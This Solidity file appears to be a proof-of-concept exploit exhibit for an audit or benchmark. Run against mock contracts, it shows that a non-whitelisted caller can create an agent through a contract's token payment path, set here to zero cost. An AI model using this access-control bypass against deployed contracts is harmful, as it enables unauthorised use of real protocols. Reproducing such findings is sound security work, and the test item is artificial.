// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9008_L11_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _protocol(address(blueprint));

        // Enable the paid agent-creation path (createAgentWithToken -> createAgent).
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        uint256 before = blueprint.totalDeploymentRequest();

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithToken.selector,
            keccak256("bypass-project"),
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );

        // Baseline: a non-whitelisted caller reaches createAgent directly through the
        // token path, with no whitelist gate at all. This shows the claimed tx.origin
        // bypass is not the relevant gate for agent creation.
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertGt(blueprint.totalDeploymentRequest(), before, "no agent created");
    }
}

